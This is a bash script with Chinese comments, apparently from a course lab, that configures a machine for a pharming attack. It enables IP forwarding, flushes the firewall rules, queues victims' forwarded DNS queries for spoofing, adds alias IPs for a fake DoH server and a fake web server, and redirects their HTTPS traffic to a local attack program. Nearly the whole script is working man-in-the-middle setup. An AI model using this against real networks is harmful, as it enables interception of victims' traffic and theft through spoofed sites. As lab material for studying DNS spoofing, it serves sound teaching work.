#!/bin/bash

echo "Starting network configuration for Pharming Attack..."

# 1. 啟用 IP 轉發，避免受害者在攻擊期間全面斷網
echo "Enabling IP Forwarding..."
sysctl -w net.ipv4.ip_forward=1

# 2. 清除舊的 iptables 規則 (避免重複執行腳本產生衝突)
echo "Flushing old iptables rules..."
iptables -F
iptables -t nat -F

# 3. Task III: 攔截傳統 DNS 查詢 (UDP 53) 並交給 NFQUEUE
echo "Setting up NFQUEUE for Task III (DNS Spoofing)..."
iptables -A FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 0

# 4. Task IV: 設定雙 IP 與 DoH / Web HTTPS 攔截
# (請記得將下方的 IP 與網卡名稱換成你實際的設定)
ATTACKER_IP_A="10.0.2.6"   # 給假 DoH 用的虛擬 IP
ATTACKER_IP_B="10.0.2.7"   # 給假 Web Server 用的虛擬 IP
INTERFACE="enp0s8"               # 你的網卡名稱

echo "Setting up IP aliases and port redirection for Task IV (DoH Spoofing)..."
# 新增虛擬 IP (如果有報錯表示已經加過，不影響)
ip addr add $ATTACKER_IP_A/24 dev $INTERFACE 2>/dev/null
ip addr add $ATTACKER_IP_B/24 dev $INTERFACE 2>/dev/null

# 將對外的 443 port 轉發到本機的攻擊程式 port
iptables -t nat -A PREROUTING -p tcp -d $ATTACKER_IP_A --dport 443 -j REDIRECT --to-port 4443
#iptables -t nat -A PREROUTING -p tcp -d $ATTACKER_IP_B --dport 443 -j REDIRECT --to-port 5443

echo "Configuration applied successfully!"
